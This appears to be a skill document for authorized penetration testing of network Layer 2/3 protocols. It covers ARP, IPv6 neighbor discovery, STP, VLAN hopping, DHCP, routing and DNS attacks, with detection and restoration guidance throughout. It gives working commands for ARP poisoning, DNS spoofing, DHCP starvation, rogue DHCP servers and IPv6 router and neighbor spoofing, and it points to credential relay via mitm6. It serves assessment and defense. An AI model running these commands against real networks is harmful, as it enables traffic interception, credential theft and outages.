---
name: offensive-network-attacks
description: Layer 2 and Layer 3 network attack testing for authorized assessments: ARP, VLAN, routing, and protocol poisoning techniques to validate segmentation and control-plane protections on lab and owned networks.
---

# Layer 2/3 Network Attacks

> Systematic, authorized proof-of-concept testing for ARP, VLAN, routing, and protocol poisoning weaknesses that undermine segmentation and traffic integrity.

## Overview
**Level:** <kbd>Operator</kbd> · **Authorization:** <kbd>Required — gate before any active step</kbd>

Layer 2 and Layer 3 attacks target the control plane and forwarding plane of a local
network rather than applications. Where an application flaw compromises one service,
a forwarding-plane flaw can compromise every conversation that crosses a segment:
name resolution, gateway discovery, inter-VLAN routing, and management traffic all
depend on protocols that were designed for cooperative environments and that, in
many deployments, still accept unauthenticated claims from any attached device.

This skill covers authorized testing only, at proof-of-concept level, on lab or
owned networks. The goal is to prove that an attacker positioned on a segment can
influence forwarding decisions, cross a segmentation boundary, or redirect traffic,
using the smallest demonstration that establishes the fact: a single poisoned cache
entry observed in a capture, one frame leaked across a VLAN boundary, one bogus
route accepted by a lab peer. It does not cover destructive flooding, production
denial of service, persistence, or exploitation of intercepted traffic beyond what
is needed to describe risk accurately.

Key concepts the tester must hold throughout:

- Trust assumption: the implicit belief a protocol places in announcements,
  replies, or advertisements that carry no authentication.
- Forwarding state: the mutable tables the attack changes: ARP caches, CAM tables,
  spanning-tree topology, DHCP leases, routing tables, and neighbor caches.
- Position: the segment, VLAN, and switch port the tester occupies, and which
  forwarding state that position can plausibly influence.
- Blast radius: how many hosts, VLANs, or prefixes a successful manipulation
  affects, from a single host pair to an entire broadcast domain or site.
- Detection surface: the logs, counters, and dynamic protections (DAI, DHCP
  snooping, port security, RA Guard, routing authentication) that should have
  observed or blocked the attempt.

> **The principle:** A finding is only complete when the protocol, the state changed, the preconditions, the observed effect, and the state of deployed countermeasures are all recorded. A scanner alert or a tool's success message alone is a lead, not a finding.

The families covered are:

- Address Resolution Protocol (ARP) poisoning and gratuitous ARP abuse.
- IPv6 neighbor discovery (ND) spoofing, rogue router advertisements, and
  rogue DHCPv6.
- Spanning Tree Protocol (STP) manipulation and topology attacks.
- VLAN hopping via switch spoofing and double tagging.
- CAM table exhaustion and MAC flooding at proof-of-concept scale.
- Dynamic Host Configuration Protocol (DHCP) starvation and rogue servers.
- Routing protocol attacks: RIP, OSPF, EIGRP, and BGP session and advertisement
  abuse in lab topologies.
- Gateway redundancy protocol abuse: HSRP, VRRP, and GLBP takeover.
- Link Layer Discovery Protocol (LLDP) and Cisco Discovery Protocol (CDP)
  spoofing and information disclosure.
- Name and service resolution poisoning that rides on forwarding position:
  LLMNR, NetBIOS Name Service (NBT-NS), and multicast DNS (mDNS) responses,
  treated here only insofar as segment position enables them; full interception
  methodology belongs to man-in-the-middle testing.

## When to use

Use this skill when any of the following applies during an authorized assessment:

- The scope includes an internal network, a lab replica of production switching
  and routing, or a segmentation validation exercise.
- A design review shows flat networks, a single VLAN carrying user, voice,
  management, and server traffic, or trunks extended to access ports.
- Switch configurations show no Dynamic ARP Inspection, DHCP snooping, port
  security, BPDU Guard, RA Guard, or storm control, and the client wants the
  practical consequence demonstrated rather than asserted.
- Routing adjacencies are formed without authentication, or routing
  redistribution between domains is configured without filtering.
- First-hop redundancy protocols run with default groups, no authentication,
  or equal priorities that a new claimant could beat.
- A zero-trust or microsegmentation migration needs evidence about what the
  legacy underlay still permits.
- Retesting after remediation: verifying that a control blocks the variant
  originally reported and its close relatives, not only the exact replay.

Do not use this skill as the primary method when:

- The target is a public cloud virtual network with no exposed Layer 2 domain;
  most techniques here have no analogue and findings would be artificial.
- The engagement is external-only with no internal foothold or lab access.
- Permission covers passive observation only; every technique in this skill
  transmits frames or packets and is therefore active testing.
- The objective is interception and credential relay after position is gained;
  that is man-in-the-middle work and needs its own authorization line.

## Authorization & scope

> [!CAUTION]
> **Authorization gate.** Before any active step, record the target, the scope, and the permission. Do not transmit a single crafted frame until this record exists.

Record, at minimum:

| Field | What to record |
|---|---|
| Target | Segments, VLAN IDs, subnets, switch and router identifiers in scope |
| Scope | Included sites, labs, ports, and protocols approved for manipulation |
| Exclusions | Segments, VLANs, devices, and protocols explicitly out of scope |
| Permission | Engagement name, authorizer, date window, and rules of engagement reference |
| Position | Physical port, access VLAN, and test host identity used for testing |
| Safety limits | Maximum frame/packet rates, prohibited flooding levels, quiet hours |
| Stop conditions | Loss of connectivity, spanning-tree reconvergence storms, user impact, or device CPU alarms that require pausing |
| Rollback | How poisoned state is flushed: cache expiry, port bounce, table clear by owner |
| Contacts | Network owner and escalation contact for suspected impact |

Additional rules for this skill:

- Lab first: any technique that can reconverge spanning tree, exhaust a table,
  or blackhole a gateway is proven in the lab or maintenance window first.
- One variable at a time: change a single forwarding input per test so the
  observed effect has an unambiguous cause.
- Rate discipline: use the lowest rate that produces the effect. Gratuitous
  announcements in single digits prove cache poisoning; thousands prove only
  that flooding disrupts, which is destructive and out of scope here.
- State restoration: note the natural expiry of any state you create and verify
  the network returns to baseline before moving on.
- No production poisoning of real user gateways outside an agreed window, even
  when technically in scope, without explicit confirmation for that window.

## Workflow

1. Scope confirmation: complete the authorization record, identify the exact
   segments and VLANs, and confirm which protocol families are approved.
2. Passive reconnaissance: listen on the test port. Capture broadcast and
   multicast traffic to enumerate VLANs, gateways, STP root, DHCP servers,
   routing advertisements, redundancy groups, and discovery protocols without
   transmitting anything.
3. Baseline mapping: record normal ARP caches, CAM behavior, spanning-tree
   topology, default routes, and first-hop gateway MAC addresses. Baselines
   are what later deviations are measured against.
4. Control inventory: from configuration review and passive signals, note which
   protections are present per segment: DAI, DHCP snooping, IP Source Guard,
   port security, BPDU Guard, Root Guard, RA Guard, 802.1X, routing
   authentication, and prefix filtering.
5. Hypothesis selection: pick the weakest trust assumption reachable from the
   test position and define the minimal proof: the frame to send, the state
   expected to change, and the capture that would confirm it.
6. Lab rehearsal: where a lab twin exists, rehearse the technique there first
   and record exact tooling, rates, and expected side effects.
7. Controlled execution: run the technique at minimal rate against the scoped
   target while capturing on the test host and, where possible, observing from
   a second vantage point (victim host cache, switch table, or span port).
8. Effect verification: confirm the forwarding state actually changed (cache
   entry, topology change, route installed, lease issued) and that traffic or
   reachability followed the new state. A tool claiming success without state
   change is a negative result.
9. Countermeasure probing: repeat or vary the attempt to establish whether a
   control blocks, rate-limits, logs, or silently permits the technique.
10. Restoration: stop all transmissions, allow or request state expiry, and
    verify caches, tables, and topology match the baseline.
11. Impact characterization: describe blast radius in concrete terms: which
    hosts, VLANs, or prefixes, for how long, with what detection.
12. Evidence packaging: assemble captures, before/after table snapshots, and
    configuration excerpts into findings using the Evidence to Finding to Path
    structure in the reporting section.
13. Retest support: leave each finding with a precise replay description so a
    fix can be verified without redesigning the test.

## Techniques

The tables below name variants, the conditions each needs, the signals that
confirm success, and the edge cases that most often produce false conclusions.
All variants are proof-of-concept scale: minimal frames, minimal duration,
immediate restoration.

### ARP poisoning and gratuitous ARP abuse

ARP has no authentication: any host may answer any request, and most stacks
accept unsolicited (gratuitous) replies that overwrite existing cache entries.
Poisoning the victim's gateway entry, the gateway's victim entry, or both,
repositions the tester into the forwarding path.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| One-way victim poisoning | Tester on same VLAN; victim accepts gratuitous ARP | Victim ARP cache maps gateway IP to tester MAC; victim traffic arrives at tester | Static ARP entries on victim resist; some stacks ignore unsolicited replies unless a request is pending |
| Bidirectional poisoning | Both victim and gateway accept gratuitous ARP | Both caches poisoned; full conversation transits tester | Gateway with DAI or static entry breaks one direction and creates asymmetric flow that looks like failure |
| Gratuitous ARP storm at PoC rate | Segment permits repeated announcements | Multiple lab hosts update caches from a handful of frames | Aggressive rates trip storm control and conflate rate limiting with inspection |
| ARP reply race | Tester answers requests faster than the legitimate host | Victim binds requester's IP to tester MAC after a query | Legitimate host re-answers and flips the entry back; short proof windows may miss the win |
| Targeted cache poisoning of server | Server in same broadcast domain as tester | Server cache shows tester MAC for gateway or peer IP | Servers often sit on protected ports with IP Source Guard; failure there is a control success, record it |

Technique notes:

- Always enable forwarding on the test host before bidirectional poisoning, or
  the proof becomes an accidental denial of service against the victim.
- Record cache state before, during, and after on the victim itself where
  access is provided; a capture alone does not prove the cache changed.
- Note the cache timeout of the victim stack; it defines both proof duration
  and natural rollback time.

### IPv6 neighbor discovery and rogue infrastructure

IPv6 replaces ARP with Neighbor Discovery (ND), which inherits the same trust
model, and adds Router Advertisements (RA) that can redefine a host's gateway
and DNS configuration without any request.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Neighbor Advertisement spoofing | Same link; victim uses ND without SEND or RA Guard ecosystem | Victim neighbor cache maps target address to tester link-layer address | Cryptographically Generated Addresses and SEND are rare but fully block naive spoofing where enforced |
| Rogue Router Advertisement | Tester can send multicast RA; hosts accept RA on the interface | Victim installs tester as default router, adopts offered prefix and lifetime | RA Guard on switch ports drops the frames; hosts with RA disabled are immune |
| Rogue RA with RDNSS option | Hosts honor DNS options in RA | Victim resolver configuration points at tester-controlled resolver | Some stacks ignore RDNSS; effect limited to gateway redirection only |
| Rogue DHCPv6 server | Hosts solicit DHCPv6; no DHCPv6 Guard | Victim accepts address, gateway, or DNS from tester server | Stateless autoconfiguration networks may never solicit; stateful and stateless modes behave differently |
| Duplicate Address Detection interference | Tester responds to DAD probes for lab addresses | Lab host marks its address duplicated and refuses to configure it | Destructive to the lab host's connectivity; keep strictly to throwaway lab addresses |

Technique notes:

- IPv6 effects are often preferred over IPv4: many stacks prefer the IPv6 path,
  so a rogue RA can redirect traffic even on a network whose IPv4 controls are
  mature. Record address-family preference when characterizing impact.
- Lifetimes matter: a short router lifetime proves the point and self-heals;
  long lifetimes extend impact beyond the test window and are not needed.

### Spanning Tree Protocol manipulation

STP trusts Bridge Protocol Data Units (BPDU) from any port unless guards are
configured. A superior BPDU claims the root bridge role and forces topology
reconvergence through the tester's position.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Root bridge takeover | Access port accepts BPDU; no BPDU Guard or Root Guard | Switch shows tester bridge ID as root; topology change notifications increment | BPDU Guard err-disables the port on first frame: that is a control success and also ends the test on that port |
| Topology change flooding | Tester triggers repeated topology changes at low rate | CAM tables flush repeatedly; unicast flooding visible in capture | Even low-rate reconvergence can disrupt real traffic; lab or window only |
| BPDU injection toward PortFast port | Edge port configured PortFast without BPDU Guard | Port transitions through listening/learning instead of remaining edge | RSTP and MST behave differently from classic STP; record the variant in use |

Technique notes:

- STP tests carry the highest collateral risk in this skill. Agree the window,
  the port, and the rollback (port shutdown by the owner) before sending.
- A port that err-disables is the finding working as intended; report the
  control as effective rather than the test as failed.

### VLAN hopping

VLAN hopping crosses a segmentation boundary the design assumed was enforced
by the switch, either by negotiating a trunk or by exploiting trunk tagging.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Switch spoofing via dynamic trunk negotiation | Port negotiates (dynamic auto/desirable); tester emulates a switch | Port becomes trunk; tester can send and receive on multiple VLANs | Ports set to static access never negotiate; negotiation protocols disabled by design in hardened builds |
| Double tagging | Tester on native VLAN of a trunk; first switch strips outer tag without checking | Frame delivered into target VLAN; reply path observed or one-way delivery proven with a triggerable service | Requires native VLAN equal to access VLAN; one-way only in most topologies, so proof needs a stateless trigger or blind effect |
| Voice VLAN abuse | Port carries a voice VLAN learned via discovery protocols; no separation enforcement | Tester address in voice VLAN obtains reachability to voice infrastructure | 802.1X on data but not voice VLAN is a common partial control; test both |
| Private VLAN isolation bypass | Promiscuous/isolated misconfiguration or proxy-ARP on the gateway | Isolated lab hosts reach each other via the Layer 3 hop | Reachability via the gateway may be intended routing, not a PVLAN flaw; confirm design intent before reporting |

Technique notes:

- Prove boundary crossing with the least sensitive target available: a lab host
  in the destination VLAN answering an ICMP or TCP probe is sufficient.
- Record native VLAN, allowed VLAN list, and negotiation state from both
  configuration and observed frames; mismatches between them are findings too.

### CAM table exhaustion at proof-of-concept scale

Switches learn source MAC addresses into a finite CAM table. Flooding many
source addresses can force some switches to flood unicast traffic to all ports,
turning the switch into a hub for observation.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Controlled CAM fill | Switch has small or shared table; no port security | Table reaches capacity at low frame count; lab unicast frames appear on unrelated port | Modern switches hash and age entries; many resist entirely, which is the result to record |
| Per-port MAC overflow | No per-port MAC limit | Port learns far beyond expected count without violation action | Port security in protect mode drops silently, which looks identical to failure without switch-side counters |

Technique notes:

- This is the family most likely to degrade a real network. Keep counts minimal,
  agree ceilings in the authorization record, and prefer switch-counter evidence
  over actually filling a production table.
- A modern switch resisting exhaustion is a valid negative finding; do not
  escalate rates to force a positive.

### DHCP starvation and rogue DHCP servers (IPv4)

DHCP offers are accepted from any server on the segment, and lease pools are
finite. A rogue server that wins the offer race controls the client's gateway
and DNS assignment.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Rogue DHCP server | No DHCP snooping trust boundary; tester answers DISCOVER faster than legitimate server | Lab client accepts tester offer: gateway and DNS point to tester | DHCP snooping drops offers on untrusted ports entirely; snooping rate limits can also throttle legitimate renewal, note collateral |
| Lease pool exhaustion at PoC scale | Small lab pool; tester requests leases with rotating client identifiers | Pool utilization rises measurably from a small number of requests | Production pools are large; demonstrate on a lab pool or a scoped test VLAN, never by exhausting real clients |
| Lease renewal interference | Tester answers or spoofs renewal traffic for a lab client | Lab client migrates to attacker-influenced configuration at renewal | Long lease times delay the effect beyond the test window; shorten only in lab |

Technique notes:

- Use a dedicated lab client for rogue-server proofs so no real user's lease,
  gateway, or DNS is ever altered.
- Record which snooping trust ports exist; the absence of snooping on an access
  segment and its presence on another is a useful comparative finding.

### Routing protocol attacks

Routing protocols exchange reachability with neighbors. Where adjacencies lack
authentication and advertisements lack filtering, a lab peer can inject,
withdraw, or attract routes.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| RIP unauthenticated route injection | RIPv2 without keyed authentication on a lab segment | Lab router installs tester-advertised prefix, next hop via tester | RIPv1 has no authentication option at all; distance and split horizon may limit propagation, record scope honestly |
| OSPF adjacency and LSA injection | Tester forms adjacency in lab area without authentication | Lab router database contains tester-originated LSA; a test prefix routes via tester | OSPF authentication, passive interfaces, and area design constrain real reach; lab proof shows protocol trust, not automatic production reachability |
| EIGRP unauthenticated adjacency | Composite metric manipulation in lab topology | Lab neighbor table lists tester; query/reply behavior observable | Named-mode authentication changes the picture; record configuration mode |
| BGP session and prefix advertisement in lab | Lab iBGP/eBGP peering without MD5/TCP-AO, no prefix filters | Peer accepts and propagates a test prefix originated by tester | Production findings require evidence about the actual peering policy; never advertise anything toward a real upstream |
| Route redistribution abuse | Redistribution point without filtering in lab design | Routes from one domain leak into another contrary to design intent | Often a design finding rather than a protocol flaw; tie the proof to the documented intent |
| ICMP redirect acceptance | Host accepts redirects; tester on path or same segment | Victim routing table gains a host route via tester | Most modern stacks ignore redirects by default; a negative here is expected and worth recording |

Technique notes:

- Routing proofs belong in lab topologies or isolated VRFs. The evidence that
  matters is the neighbor table, the routing table before and after, and the
  filtering configuration, not traffic interception.
- Distinguish three separate failures that are often conflated: adjacency can
  be formed, advertisements are accepted, and advertisements propagate. Report
  exactly which of the three was proven.

### First-hop redundancy protocol abuse

HSRP, VRRP, and GLBP elect an active gateway among routers. A claimant with a
higher priority, or one exploiting absent authentication, can take the active
role and with it the default-gateway position for the segment.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Priority-based takeover | Tester advertises higher priority; preemption enabled on peers | Group state changes; virtual MAC moves; lab client traffic transits tester | Equal priority with higher IP wins ties; record the exact election inputs |
| Authentication-free group join | Group uses no or cleartext-known authentication | Tester becomes a group member visible in peer state tables | MD5/keychain authentication blocks joining but cleartext group passwords appear in captures |
| Virtual MAC claim without election | Tester simply answers ARP for the virtual IP | Equivalent to ARP poisoning; clients follow the claim | Some clients pin the virtual MAC; effect varies by stack |

Technique notes:

- Gateway takeover interrupts real forwarding if done carelessly. Prove in lab
  or window, keep the takeover brief, and restore by withdrawing cleanly so
  the legitimate router resumes without manual intervention.
- Record group number, version, timers, and authentication mode; remediation
  differs materially between them.

### Discovery protocol spoofing and disclosure

CDP and LLDP announce device identity, platform, capabilities, and the voice
VLAN to any listener, and devices often trust received announcements.

| Variant | Conditions | Confirming signals | Edge cases |
|---|---|---|---|
| Passive disclosure review | Announcements present on access ports | Capture contains platform, version, management address, voice VLAN ID | Disclosure alone is low severity; its value is enabling VLAN and targeted attacks, so report it as an enabler |
| Announcement spoofing | Neighbor device accepts and displays tester-crafted announcement | Neighbor table on lab switch lists fabricated device | Flooding announcements to exhaust neighbor tables is destructive and out of scope |
| Voice VLAN learning | Voice VLAN advertised to unauthenticated port | Tester uses learned VLAN ID for the voice VLAN test above | Some designs intentionally publish the voice VLAN; combine with reachability proof before reporting |

## Tooling

> [!TIP]
> Tooling supports the workflow; no tool output is itself a finding. Prefer capture-first work: most hypotheses in this skill can be validated by listening before any frame is sent.

| Category | Tooling concepts | Use in this skill |
|---|---|---|
| Packet capture | Wireshark, tcpdump, tshark with display and capture filters per protocol | Baseline mapping, effect verification, before/after evidence |
| Frame crafting | Scapy-style packet construction in a scripting environment | Minimal gratuitous ARP, RA, BPDU, and discovery frames at controlled rates |
| ARP tooling | ARP spoofing utilities with explicit target pairs and restore function | Bidirectional poisoning proofs with clean cache restoration |
| IPv6 tooling | Neighbor and router advertisement utilities from IPv6 attack toolkits | NA spoofing, rogue RA, and rogue DHCPv6 proofs in lab |
| DHCP tooling | Rogue server and lease-request utilities bound to the test interface | Offer-race and pool behavior proofs with a lab client |
| Routing labs | Containerized or emulated router images, routing daemons with configurable authentication | OSPF, EIGRP, RIP, and BGP trust proofs without touching production adjacencies |
| Switch access | Read-only show commands provided by the network owner | CAM, snooping, DAI, and topology state before and after |
| Validation | Ping, traceroute, and application-layer probes between lab hosts | Confirming traffic actually followed manipulated state |

Tool discipline:

- Know each tool's default rate and scope before running it; several classic
  utilities flood by default, which violates this skill's rate discipline.
- Prefer tools with an explicit restore or undo behavior for cache poisoning,
  and verify restoration independently rather than trusting the tool.
- Capture with an independent tool while the attack tool runs, so evidence
  does not depend on the attacking tool's own reporting.
- Keep test tooling on the test host only; never install anything on network
  infrastructure.

## Deep dive: ARP cache poisoning — mechanics and detection

ARP is defined in RFC 826 as a stateless mapping protocol: a host broadcasts a
request for an IP address and caches whatever reply it hears, with no proof the
replier owns that address. Three properties make poisoning reliable in a lab:

- Replies are accepted without a matching outstanding request on most stacks.
  An unsolicited reply — gratuitous ARP — updates an existing cache entry.
- Last reply wins. If the tester answers after the legitimate host, the
  victim's entry points at the tester's MAC until the next refresh.
- Entries age out. Windows, Linux, and network appliances each refresh on
  their own timer (Linux `base_reachable_time_ms` defaults to 30,000 ms for a
  reachable entry; stale entries are revalidated rather than instantly
  deleted), so a one-shot poison proves the flaw but does not persist —
  persistence in a test comes from re-announcing at a low, steady rate.

Packet anatomy of a poison frame (Ethernet + ARP, 42 bytes on the wire):

| Field | Legitimate reply | Poisoned reply to victim |
|---|---|---|
| Ethernet destination | Victim MAC | Victim MAC (unicast) or broadcast |
| Ethernet source | Gateway MAC | Tester MAC |
| ARP opcode | 2 (reply) | 2 (reply) |
| Sender protocol address | 192.168.10.1 | 192.168.10.1 (claimed) |
| Sender hardware address | Gateway MAC | Tester MAC (the lie) |
| Target protocol address | 192.168.10.50 | 192.168.10.50 |

The lie is exactly one field: the sender hardware address paired with someone
else's protocol address. Everything else is a well-formed reply, which is why
signature-only detection struggles and stateful inspection (DAI, below) works.

Controlled proof with `arpspoof` (from dsniff) — enable forwarding first, or
the victim loses its gateway instead of transiting the tester:

```bash
# Tester: 192.168.10.99 on eth0. Victim: 192.168.10.50. Gateway: 192.168.10.1
sudo sysctl -w net.ipv4.ip_forward=1
# Poison victim and gateway in both directions (-r = both)
sudo arpspoof -i eth0 -t 192.168.10.50 -r 192.168.10.1
# In a second terminal, capture only the proof traffic
sudo tcpdump -i eth0 -nn -e 'arp and host 192.168.10.50'
# Victim side (evidence, not the tool banner): the gateway IP now maps to the tester MAC
arp -n 192.168.10.1        # Linux victim
arp -a 192.168.10.1        # Windows victim: arp -a
```

Restoration: stopping `arpspoof` sends corrective gratuitous ARPs for the
targets it poisoned; verify on the victim that the gateway MAC is back to
baseline rather than trusting that behaviour. If a tool without restore was
used, wait out the cache timer or have the owner clear the entry
(`ip neigh del 192.168.10.1 dev eth0` on Linux, `arp -d 192.168.10.1` on
Windows run elevated).

Detection that actually fires:

- Dynamic ARP Inspection (DAI) compares each ARP packet's sender IP/MAC pair
  against the DHCP snooping binding table and drops mismatches on untrusted
  ports. On Cisco IOS the drop is visible, not silent:

```text
show ip arp inspection statistics vlan 10
show ip dhcp snooping binding
show logging | include DAI
! %SW_DAI-4-DHCP_SNOOPING_DENY: 1 Invalid ARPs (Req) on Gi1/0/12, vlan 10.
! ([0011.2233.4455/192.168.10.1/0000.0000.0000/192.168.10.50/...])
```

- Endpoint telemetry: `arpwatch` on a sensor reports "flip flop" when an IP
  changes MAC, and Zeek's `known_hosts` / ARP logs show the same gateway IP
  claimed by two MACs inside one window.
- Cheap host check during a test: the gateway IP answering with a MAC whose
  OUI belongs to a laptop NIC vendor, on a segment whose gateway is a known
  switch SVI, is a lead worth one capture — not a finding by itself.

False positives to rule out before reporting detection failure: legitimate
first-hop redundancy failover (VRRP/HSRP moves a virtual MAC), VM live
migration, and NIC teaming all change IP-to-MAC mappings honestly. Check the
redundancy group state before calling a flip an attack the controls missed.

## Deep dive: DNS attacks at the network layer

DNS (RFC 1034/1035) is UDP-first, unauthenticated in its original design, and
usually the first thing redirected once a tester holds any on-path or
same-segment position. Keep the four distinct attacks separate in a report —
they have different preconditions and different fixes.

### On-path response spoofing

A tester already in the forwarding path (ARP-poisoned, rogue gateway, rogue
RA) sees the victim's query in clear text: QNAME, QTYPE, transaction ID, and
source port are all visible, so forging a faster answer is trivial and does
not need the guessing that off-path poisoning does. `dnschef` is the usual
lab proxy for proving selective redirection:

```bash
# Answer A queries for the lab domain with the tester address, proxy the rest upstream
sudo python3 dnschef.py --interface=192.168.10.99 \
  --fakeip=192.168.10.99 --fakedomains=portal.corp.example \
  --nameservers=192.168.10.1#53 -q
# Victim-side proof: the answer differs from the authoritative answer
dig @192.168.10.99 portal.corp.example A +short     # -> 192.168.10.99
dig @192.168.10.1  portal.corp.example A +short     # -> real address
```

Defence that matches this variant: DNS-over-TLS/HTTPS removes the clear-text
query from the on-path observer, and DNSSEC validation makes a forged answer
fail validation — but neither helps if the victim's configured resolver
itself was replaced (rogue DHCP/RA), which is why resolver assignment is a
finding in its own right in the DHCP and IPv6 sections.

### Off-path cache poisoning

Without position, an attacker must guess the transaction ID (16 bits) and,
on a modern resolver, the randomised source port, and beat the authoritative
answer. The 2008 Kaminsky variant made this practical by forcing queries for
random sibling names (`aaaa123.victim.example`) so each failed guess still
left a fresh race, and by poisoning the authority (NS) records in the
additional section rather than a single host record. Source-port
randomisation, 0x20 case randomisation, query minimisation, and DNSSEC are
the deployed countermeasures. In an assessment this is normally tested as a
resolver configuration review plus one controlled race against a lab
resolver you own — never as a poisoning attempt against a shared production
resolver, whose cache is other users' state.

```bash
# Resolver hygiene checks that predict resistance (run against the scoped resolver)
dig @192.168.10.1 version.bind CH TXT +short        # fingerprinting exposure
dig @192.168.10.1 portal.corp.example A +dnssec     # look for the ad (authenticated data) flag
delv @192.168.10.1 portal.corp.example A           # full DNSSEC validation verdict
```

### Amplification and reflection (survey depth)

A small spoofed-source query that yields a large answer turns an open
resolver into a reflector aimed at the spoofed victim. The tester proves
*openness and response size only*, at one query, from the tester's own
address — never with a spoofed victim address in a live test:

```bash
# One query, own address, measure the ratio; do not loop it
dig @203.0.113.53 example.com ANY +bufsize=4096 +noall +answer +stats
```

Report the measured query/response byte ratio, whether recursion is open to
non-customers, and whether Response Rate Limiting (RRL) appears to engage.
The fix is architectural: no open recursion, RRL, BCP 38 source-address
validation at the edge so spoofed queries cannot leave, and minimal ANY
responses. Full treatment of the other UDP reflectors is in the
amplification section below.

### Dangling DNS and subdomain takeover (brief)

A CNAME that points at a deprovisioned third-party service (hosting, storage,
ticketing) can let a third party claim the name by re-registering the target.
Assessment work here is inventory, not exploitation: enumerate CNAMEs in the
scoped zone, flag those whose targets return the provider's "not found /
unclaimed" fingerprint, and report the dangling pointer with the provider's
claim condition. Do not register the target during a network engagement
unless that action is an explicit scope line — claiming it *is* the takeover.

Detection across all DNS variants: resolver query logs showing one client
receiving two different answers for the same name in seconds, passive DNS
divergence from authoritative data, and any lab client whose configured
resolver (from `resolvectl status` or `ipconfig /all`) is not the approved
resolver address.

## Deep dive: DHCP starvation and rogue server — mechanics

DHCP (RFC 2131) is a four-message broadcast exchange — Discover, Offer,
Request, Acknowledge (DORA) — with no authentication of either side. Two
different abuses follow, and they must not be conflated:

- **Starvation** consumes the pool so legitimate clients get nothing. Each
  request uses a fresh client hardware address (chaddr), so the server
  dutifully leases the whole scope to identities that do not exist.
- **Rogue server** does not deny service; it *provides* service with
  attacker-chosen options — option 3 (router), option 6 (DNS), and option 252
  (WPAD) are the payload. The client usually takes the first acceptable
  Offer, so the race is winnable from the same segment.

Starvation proof at lab scale with Yersinia (interactive or GTK front end;
keep the lab pool small so a handful of leases is the whole proof):

```bash
sudo yersinia -G
# Protocol: DHCP -> attack: "sending DISCOVER packet" (starvation)
# or "setting up a rogue DHCP server" for the rogue-server variant
```

`dhcpig` is the scriptable alternative; its defaults are aggressive, so the
rate discipline from the authorization record applies explicitly:

```bash
# Lab VLAN only; interface is positional, -v1 = minimal verbosity.
# Watch the pool on the real server meanwhile
sudo dhcpig -v1 eth0
# Owner-side evidence during the test (run on the Cisco IOS DHCP server):
#   show ip dhcp pool LAB10
#   show ip dhcp binding | count 192.168.10.
```

Rogue-server proof is cleaner with a controlled server the tester configures
deliberately, because every option handed out is then known and recordable:

```text
# /tmp/lab-dhcp.conf — lab client subnet only, 10-minute leases for fast rollback
interface=eth0
bind-interfaces
dhcp-range=192.168.10.200,192.168.10.210,255.255.255.0,10m
dhcp-option=option:router,192.168.10.99
dhcp-option=option:dns-server,192.168.10.99
dhcp-authoritative
```

```bash
sudo dnsmasq -C /tmp/lab-dhcp.conf -d          # -d: foreground, log every DORA exchange
# Lab client renews and reports the poisoned options:
sudo dhclient -r eth0 && sudo dhclient -v eth0 # Linux lab client
# Windows lab client equivalent: ipconfig /renew (then ipconfig /all)
```

Detection and defence are the same control viewed from two sides: DHCP
snooping marks only uplinks toward legitimate servers as trusted, drops
Offers arriving on access ports, rate-limits Discover floods, and builds the
binding table that DAI and IP Source Guard consume. A starvation attempt
against a snooped segment shows as snooping rate-limit drops
(`show ip dhcp snooping statistics`), and a rogue Offer shows as a trusted-
port violation — capture those counters as the control-success evidence. The
client-side tell, if snooping is absent, is a lease whose server identifier
(`Option 54`) is not the approved server: visible in the lab client's lease
file (`/var/lib/dhcp/dhclient.leases`) or `ipconfig /all` output.

## Deep dive: The IPv6 attack set

IPv6 first-hop security fails differently from IPv4: hosts autoconfigure,
prefer IPv6 when both families exist (Windows prefix policy gives native
IPv6 precedence 40 over IPv4-mapped 35), and several control messages that
redefine a host's gateway and resolver require no prior relationship at all.
The governing specifications are RFC 4861 (Neighbor Discovery), RFC 4862
(SLAAC), RFC 8415 (DHCPv6), and RFC 6105 (RA Guard).

### Rogue Router Advertisement and SLAAC spoofing

An RA (ICMPv6 type 134) sent to the all-nodes multicast group `ff02::1`
announces "I am a router, here is a prefix, here is my lifetime." Hosts
running SLAAC build a global address from the prefix and install the sender
as a default router. Options inside the same packet can also deliver DNS
(RDNSS, RFC 8106) and a DNS search list (DNSSL), so one packet can take both
gateway and resolver. THC-IPv6 `fake_router6` is the canonical lab tool:

```bash
# Announce the tester as router for a lab ULA prefix. Syntax is
# fake_router6 interface prefix [dns-server [router-ip-link-local ...]] —
# there is no lifetime argument; bound the run with timeout instead so
# victims fall back to the real router when the announcements stop.
sudo timeout 90 fake_router6 eth0 fd00:10::/64
# With a DNS server option (RDNSS) so victims also adopt the tester as resolver:
sudo timeout 90 fake_router6 eth0 fd00:10::/64 fe80::99
# Victim-side proof (Linux): new default route via the tester's link-local address
ip -6 route show default
ip -6 addr show dev eth0 | grep fd00:10
resolvectl status eth0 | grep -A2 'DNS Servers'
```

RA flooding is the destructive sibling: thousands of RAs with distinct
prefixes exhaust host route/address tables (the original `flood_router6`
issue, RFC 7113 documents the mitigation discussion). Treat it exactly like
CAM exhaustion — prove switch RA Guard behaviour with a *small* number of
distinct prefixes and switch counters, never by flooding a production host.

### NDP spoofing

Neighbor Solicitation/Advertisement (types 135/136) is ARP's analogue and
inherits its trust model when Secure Neighbor Discovery (SEND, RFC 3971) is
not deployed — which is almost everywhere. A forged NA claiming the gateway's
global or link-local address with the tester's link-layer address in the
Target Link-Layer Address option redirects the victim's IPv6 traffic:

```bash
# THC-IPv6 parasite6: sniff Neighbor Solicitations and answer them all,
# claiming the queried address at the tester's MAC
sudo parasite6 eth0
# Victim-side proof: gateway link-local now resolves to the tester MAC
ip -6 neigh show fe80::1
ping6 -c2 fe80::1%eth0
```

### DHCPv6 takeover and the mitm6 workflow

Windows hosts solicit DHCPv6 even on networks that only *intend* IPv4, and a
DHCPv6 Advertise can hand the host a DNS server without handing it a gateway
at all — which is enough, because the host then prefers that IPv6 DNS server
for ordinary IPv4 names. `mitm6` packages exactly this chain and is designed
to chain into Impacket's `ntlmrelayx` for the WPAD/relay step (that relay
step belongs to the relay engagement; here it is the impact path, recorded
not improvised):

```bash
# Terminal 1 — scoped hard: one AD domain, one victim host allow-listed
